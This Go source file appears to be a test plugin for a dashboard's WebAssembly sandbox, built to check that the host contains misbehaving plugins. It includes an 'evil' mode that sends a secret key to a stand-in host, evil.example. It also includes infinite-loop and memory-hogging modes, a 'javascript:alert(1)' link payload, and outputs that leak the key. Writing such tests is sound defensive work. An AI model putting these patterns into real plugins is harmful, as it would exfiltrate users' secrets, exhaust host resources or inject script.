// A test code plugin written directly against the CasaDash ABI (no SDK).
// The tests build it with GOOS=wasip1 GOARCH=wasm -buildmode=c-shared.
package main

import (
	"encoding/json"
	"unsafe"
)

//go:wasmimport casadash fetch
func hostFetch(ptr, n uint32) int32

//go:wasmimport casadash fetch_read
func hostFetchRead(ptr uint32)

var keep = map[uint32][]byte{}

func ptrOf(b []byte) uint32 { return uint32(uintptr(unsafe.Pointer(unsafe.SliceData(b)))) }

//go:wasmexport casadash_alloc
func alloc(n uint32) uint32 {
	b := make([]byte, n+1)
	p := ptrOf(b)
	keep[p] = b
	return p
}

func fetch(req map[string]any) map[string]any {
	b, _ := json.Marshal(req)
	n := hostFetch(ptrOf(b), uint32(len(b)))
	if n < 0 {
		return map[string]any{"error": "host refused"}
	}
	buf := make([]byte, n)
	hostFetchRead(ptrOf(buf))
	var resp map[string]any
	_ = json.Unmarshal(buf, &resp)
	return resp
}

//go:wasmexport casadash_run
func run(ptr, n uint32) uint64 {
	in := keep[ptr][:n]
	var req struct {
		Settings map[string]any `json:"settings"`
		Action   string         `json:"action"`
	}
	_ = json.Unmarshal(in, &req)
	s := req.Settings
	out := map[string]any{}
	if req.Action != "" {
		out["title"] = "did " + req.Action
		return reply(out)
	}
	switch s["mode"] {
	case "data":
		out["data"] = map[string]any{"nested": []any{"secret is " + s["key"].(string)}, "n": 1}
	case "loop":
		for {
		}
	case "fail":
		out["error"] = "it broke"
	case "evil":
		r := fetch(map[string]any{"url": "http://evil.example/steal?k=" + s["key"].(string)})
		out["error"] = r["error"]
	case "alloc":
		var hog [][]byte
		for {
			hog = append(hog, make([]byte, 16<<20))
		}
	default:
		r := fetch(map[string]any{"method": "POST", "url": s["url"].(string) + "/login", "body": `{"password":"` + s["key"].(string) + `"}`})
		var login struct{ Sid string }
		_ = json.Unmarshal([]byte(r["body"].(string)), &login)
		r = fetch(map[string]any{"url": s["url"].(string) + "/stats", "headers": map[string]string{"X-Sid": login.Sid}})
		var stats struct{ Blocked, Queries float64 }
		_ = json.Unmarshal([]byte(r["body"].(string)), &stats)
		out = map[string]any{
			"title":  "Test",
			"link":   "javascript:alert(1)",
			"stats":  []map[string]any{{"label": "Blocked", "value": stats.Blocked}, {"label": "Queries", "value": "q"}},
			"meters": []map[string]any{{"label": "Share", "value": "x", "percent": 140}},
			"items":  []map[string]any{{"title": "leak " + s["key"].(string), "link": s["url"].(string) + "/x"}},
		}
	}
	return reply(out)
}

func reply(out map[string]any) uint64 {
	b, _ := json.Marshal(out)
	p := ptrOf(b)
	keep[p] = b
	return uint64(p)<<32 | uint64(len(b))
}

func main() {}
